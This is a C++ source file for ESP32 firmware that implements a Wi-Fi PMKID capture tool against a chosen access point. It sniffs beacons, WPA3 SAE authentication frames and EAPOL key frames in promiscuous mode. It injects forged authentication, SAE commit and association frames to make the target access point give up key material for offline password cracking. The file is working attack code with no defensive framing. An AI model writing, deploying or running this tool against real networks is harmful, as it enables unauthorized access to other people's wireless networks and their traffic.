#include "pmkid.h"
#include <WiFi.h>
#include <esp_wifi.h>
#include <string.h>

static QueueHandle_t queue_ = nullptr;
static uint8_t targetBssid_[6];
static bool    capturing_ = false;
static PmkApSecurity targetSec_{};

static void IRAM_ATTR onPacket(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (!capturing_ || !queue_ || (type != WIFI_PKT_MGMT && type != WIFI_PKT_DATA)) return;
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    const uint8_t *p = pkt->payload;
    uint32_t len = pkt->rx_ctrl.sig_len;
    if (len < 24) return;

    if (memcmp(p + 4, targetBssid_, 6) != 0 && memcmp(p + 10, targetBssid_, 6) != 0) return;   // addr1 / addr2

    uint8_t fcByte0 = p[0], fcByte1 = p[1];
    uint8_t type11 = (fcByte0 >> 2) & 0x3, subtype = (fcByte0 >> 4) & 0xF;

    PmkCapEvent ev{};
    ev.rssi = pkt->rx_ctrl.rssi;

    if (type11 == 0 && (subtype == 8 || subtype == 5)) {   // beacon or probe response
        ev.isBeacon = true;
        ev.isSae = false;
        uint32_t n = len > sizeof(ev.raw) ? sizeof(ev.raw) : len;
        memcpy(ev.raw, p, n);
        ev.len = n;
        xQueueSendFromISR(queue_, &ev, nullptr);
        return;
    }

    if (type11 == 0 && subtype == 11) {   // Authentication frame (WPA3 SAE commit / confirm)
        uint16_t trans = 0, status = 0;
        if (pmkIsSaeAuth(p, len, trans, status)) {
            ev.isBeacon = false;
            ev.isSae = true;
            uint32_t n = len > sizeof(ev.raw) ? sizeof(ev.raw) : len;
            memcpy(ev.raw, p, n);
            ev.len = n;
            xQueueSendFromISR(queue_, &ev, nullptr);
            return;
        }
    }

    if (type11 != 2) return;   // only care about data frames beyond this point
    if (fcByte1 & 0x40) return;   // Protected bit set: not a plaintext EAPOL frame, skip

    uint32_t hdrLen = 24 + ((subtype & 0x08) ? 2 : 0);   // +2 for the QoS Control field on QoS data
    if (len < hdrLen + 8) return;
    const uint8_t *llc = p + hdrLen;
    // LLC/SNAP: AA AA 03 00 00 00 <ethertype>. EAPOL's ethertype is 0x888E.
    if (llc[0] != 0xAA || llc[1] != 0xAA || llc[2] != 0x03 || llc[6] != 0x88 || llc[7] != 0x8E) return;

    ev.isBeacon = false;
    ev.isSae = false;
    uint32_t n = len > sizeof(ev.raw) ? sizeof(ev.raw) : len;
    memcpy(ev.raw, p, n);
    ev.len = n;
    xQueueSendFromISR(queue_, &ev, nullptr);
}

void pmkBegin()
{
    queue_ = xQueueCreate(24, sizeof(PmkCapEvent));
}

bool pmkStartCapture(const uint8_t bssid[6], int channel)
{
    if (!queue_) return false;
    memcpy(targetBssid_, bssid, 6);
    memset(&targetSec_, 0, sizeof(targetSec_));
    xQueueReset(queue_);
    esp_wifi_set_promiscuous(false);
    wifi_promiscuous_filter_t filter = {WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA};
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous_rx_cb(&onPacket);
    if (esp_wifi_set_promiscuous(true) != ESP_OK) return false;
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    capturing_ = true;
    return true;
}

void pmkStopCapture()
{
    capturing_ = false;
    esp_wifi_set_promiscuous(false);
}

// Builds the fixed 24-byte 802.11 MAC header shared by the two injected frame types.
static int buildHeader(uint8_t *f, uint16_t fc, const uint8_t bssid[6])
{
    uint8_t mac[6];
    esp_wifi_get_mac(WIFI_IF_STA, mac);
    f[0] = fc & 0xFF; f[1] = (fc >> 8) & 0xFF;          // frame control
    f[2] = 0; f[3] = 0;                                  // duration
    memcpy(f + 4, bssid, 6);                             // addr1: receiver (the AP)
    memcpy(f + 10, mac, 6);                              // addr2: transmitter (us)
    memcpy(f + 16, bssid, 6);                             // addr3: BSSID
    f[22] = 0; f[23] = 0;                                 // sequence control (driver fills it in)
    return 24;
}

void pmkSendAuth(const uint8_t bssid[6], int channel)
{
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    uint8_t f[24 + 6];
    int n = buildHeader(f, 0x00B0, bssid);   // type=mgmt, subtype=auth
    f[n++] = 0x00; f[n++] = 0x00;            // algorithm: open system
    f[n++] = 0x01; f[n++] = 0x00;            // transaction sequence: 1
    f[n++] = 0x00; f[n++] = 0x00;            // status code (unused in a request, sent as 0)
    esp_wifi_80211_tx(WIFI_IF_STA, f, n, true);
}

void pmkSendSaeCommit(const uint8_t bssid[6], int channel)
{
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    uint8_t f[256];
    int n = buildHeader(f, 0x00B0, bssid);   // type=mgmt, subtype=auth
    n += pmkBuildSaeCommitBody(f + n, 19);
    esp_wifi_80211_tx(WIFI_IF_STA, f, n, true);
}

void pmkSendAssoc(const uint8_t bssid[6], int channel, const char *ssid, int retry)
{
    esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    static const uint8_t RATES[] = {0x82, 0x84, 0x8B, 0x96, 0x0C, 0x12, 0x18, 0x24};

    uint8_t secIe[32];
    int secIeLen = pmkBuildSecurityIe(targetSec_, retry, secIe);

    uint8_t f[256];
    int n = buildHeader(f, 0x0000, bssid);   // type=mgmt, subtype=assoc request

    f[n++] = 0x11; f[n++] = 0x00;            // capability info: ESS + Privacy
    f[n++] = 0x0A; f[n++] = 0x00;            // listen interval

    size_t ssidLen = strnlen(ssid, 32);
    f[n++] = 0x00; f[n++] = (uint8_t)ssidLen;   // SSID element
    memcpy(f + n, ssid, ssidLen); n += ssidLen;

    f[n++] = 0x01; f[n++] = sizeof(RATES);       // supported rates element
    memcpy(f + n, RATES, sizeof(RATES)); n += sizeof(RATES);

    memcpy(f + n, secIe, secIeLen); n += secIeLen;

    esp_wifi_80211_tx(WIFI_IF_STA, f, n, true);
}

bool pmkPoll(PmkCapEvent &ev)
{
    if (!queue_) return false;
    bool ok = (xQueueReceive(queue_, &ev, 0) == pdTRUE);
    if (ok && ev.isBeacon) {
        pmkParseBeacon(ev.raw, ev.len, targetSec_);
    }
    return ok;
}

const PmkApSecurity &pmkTargetSecurity()
{
    return targetSec_;
}
